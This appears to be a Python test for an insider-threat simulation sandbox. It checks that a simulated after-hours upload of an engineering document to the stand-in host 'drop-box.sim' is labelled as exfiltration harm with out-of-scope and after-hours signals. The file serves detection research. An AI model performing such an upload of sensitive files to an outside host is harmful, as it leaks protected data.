"""SCR-12: state-first labels retain evidence for each Critical Path stage."""
from datetime import datetime
from pathlib import Path

from insider_sandbox.engine import Run
from insider_sandbox.scenario import load
from insider_sandbox.telemetry.labels import run_oracles
from insider_sandbox.telemetry.record import RunRecord
from insider_sandbox.telemetry.stages import stage_rows


def test_protected_upload_retains_harm_and_signals():
    scenario = load(Path(__file__).parents[1] / "scenarios/gov_contractor.yaml")
    run = Run(scenario)
    run.run_sync()
    run.mitigations["M1057"] = False
    action = run.exec_tool(run.emps["e_fin1"], "web.upload", {
        "url": "https://drop-box.sim", "path": "/eng/sensor-icd-rev4.txt"
    }, datetime(2026, 3, 3, 18))
    record = RunRecord.of(run)
    labels = run_oracles(record)
    evidence = record.event_label_evidence(action["event_id"])
    assert {(item["kind"], item["oracle"]) for item in evidence} == {
        ("harm", "exfiltration"), ("signal", "out_of_scope_access"),
        ("signal", "after_hours_sensitive")
    }
    assert record.event_labels()[action["event_id"]]["kind"] == "harm"
    row = next(row for row in stage_rows(record, labels) if row["agent_id"] == "e_fin1" and row["day"] == 2)
    assert row["stage"] == "insider_act"
    assert action["event_id"] in row["evidence"]["insider_act"]
